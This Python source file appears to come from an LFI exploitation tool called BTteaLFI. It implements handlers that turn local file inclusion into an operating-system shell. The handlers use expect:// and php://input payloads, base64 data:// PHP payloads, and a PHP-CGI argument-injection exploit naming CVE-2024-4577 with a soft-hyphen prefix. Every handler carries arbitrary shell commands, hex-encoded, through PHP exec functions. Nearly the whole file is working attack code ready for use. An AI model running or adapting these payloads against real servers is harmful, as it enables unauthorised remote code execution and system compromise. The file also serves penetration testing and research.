# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import base64
from lib.os_shell.base import BaseRceHandler
from lib.logger import random_string


class ExpectHandler(BaseRceHandler):

    def execute(self, cmd):
        escaped = cmd.replace("'", "'\\''")
        wrapper = (f"sh -c 'echo {self.prefix_marker};"
                   f"{escaped};echo {self.suffix_marker}'")
        payload = f'expect://{wrapper}'

        resp = self._send_lfi(payload)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


class PhpInputHandler(BaseRceHandler):

    def setup(self):
        if self.finding.http_method != 'GET':
            self.logger.debug(
                "php://input os-shell requires GET injection "
                "(POST body is used for PHP code)")
            return False

        def php_exec_fn(php):
            code = f'<?php {php} ?>'
            resp = self._send_lfi(
                'php://input',
                method_override='POST',
                post_body=code)
            if resp and resp != 'Q' and resp != '':
                return resp.body
            return None
        self._probe_disable_functions(php_exec_fn)

        for func_name in self._get_available_exec_funcs():
            test_marker = random_string()
            self._exec_func = func_name
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self.logger.info(
                    f'using {func_name}() for php://input',
                    bold=True)
                return True
            self.logger.debug(
                f'{func_name}: test failed')
        return False

    def execute(self, cmd):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo "{self.prefix_marker}";'
            f'{exec_code};'
            f'echo "{self.suffix_marker}";die;?>')

        resp = self._send_lfi(
            'php://input',
            method_override='POST',
            post_body=php_code)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


class CgiHandler(BaseRceHandler):

    INCLUDE_DIRECTIVES = ['auto_prepend_file', 'auto_append_file']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        is_4577 = 'CVE-2024-4577' in self.finding.technique_type
        self.first_d = (self.finding.extra.get(
            'soft_hyphen_prefix', '%ADd') if is_4577 else '-d')
        self.cgi_path = self.finding.extra.get('cgi_path', '')
        self._include_directive = self.finding.extra.get(
            'include_directive', 'auto_prepend_file')
        self._use_input = False

    def setup(self):
        directives = list(self.INCLUDE_DIRECTIVES)
        if self._include_directive in directives:
            directives.remove(self._include_directive)
            directives.insert(0, self._include_directive)

        for directive in directives:
            self._include_directive = directive
            for use_input in (False, True):
                self._use_input = use_input
                for func_name in self._get_available_exec_funcs():
                    self._exec_func = func_name
                    test_marker = random_string()
                    output = self.execute(f'echo {test_marker}')
                    if output and test_marker in output:
                        mode = ('php://input'
                                if use_input else 'data://')
                        self.logger.info(
                            f"CGI RCE via {mode} "
                            f"({directive}, {func_name})",
                            bold=True)
                        return True
        return False

    def _build_cgi_query(self, value, need_url_include=False):
        q = (f'{self.first_d}+cgi.force_redirect%3d0'
             f'+-d+cgi.redirect_status_env')
        if need_url_include:
            q += '+-d+allow_url_include%3d1'
        q += f'+-d+{self._include_directive}%3d{value}'
        return q

    def execute(self, cmd):
        target = self.config.target.parsed_url

        if self.cgi_path:
            base_url = (f'{target.protocol}://{target.netloc}'
                        f'{self.cgi_path}')
        else:
            base_url = (f'{target.protocol}://{target.netloc}'
                        f'{target.uri}')

        if self._use_input:
            return self._execute_input(cmd, base_url)
        return self._execute_data(cmd, base_url)

    def _execute_data(self, cmd, base_url):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo"{self.prefix_marker}";'
            f'{exec_code};'
            f'echo"{self.suffix_marker}";die;?>')
        b64 = base64.b64encode(php_code.encode()).decode()
        safe_b64 = (b64.replace('+', '%2B')
                       .replace('/', '%2F')
                       .replace('=', '%3D'))
        value = f'%22data://text/plain%3bbase64,{safe_b64}%22'

        query = self._build_cgi_query(
            value, need_url_include=True)
        exploit_url = f'{base_url}?{query}'

        self.logger.payload(exploit_url)
        resp = self.client.send_request(url_override=exploit_url)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)

    def _execute_input(self, cmd, base_url):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo"{self.prefix_marker}";'
            f'{exec_code};'
            f'echo"{self.suffix_marker}";die;?>')

        query = self._build_cgi_query(
            'php://input', need_url_include=True)
        exploit_url = f'{base_url}?{query}'

        self.logger.payload(exploit_url)
        resp = self.client.send_request(
            url_override=exploit_url,
            method_override='POST',
            post_override=php_code,
            extra_headers={
                'Content-Type': 'application/x-www-form-urlencoded'})
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)


class DataWrapperHandler(BaseRceHandler):

    def setup(self):
        for func_name in self._get_available_exec_funcs():
            self._exec_func = func_name
            test_marker = random_string()
            output = self.execute(f'echo {test_marker}')
            if output and test_marker in output:
                self.logger.info(
                    f'using {func_name}() for data://',
                    bold=True)
                return True
            self.logger.debug(f'{func_name}: test failed')
        return False

    def execute(self, cmd):
        hex_cmd = cmd.encode().hex()
        exec_code = self._php_exec_code(
            self._exec_func or 'passthru',
            f'hex2bin("{hex_cmd}")')
        php_code = (
            f'<?php echo "{self.prefix_marker}";'
            f'{exec_code};'
            f'echo "{self.suffix_marker}";die;?>')
        b64 = base64.b64encode(php_code.encode()).decode()
        safe_b64 = (b64.replace('+', '%2B')
                       .replace('/', '%2F')
                       .replace('=', '%3D'))
        payload = f'data://text/plain;base64,{safe_b64}'

        resp = self._send_lfi(payload)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)
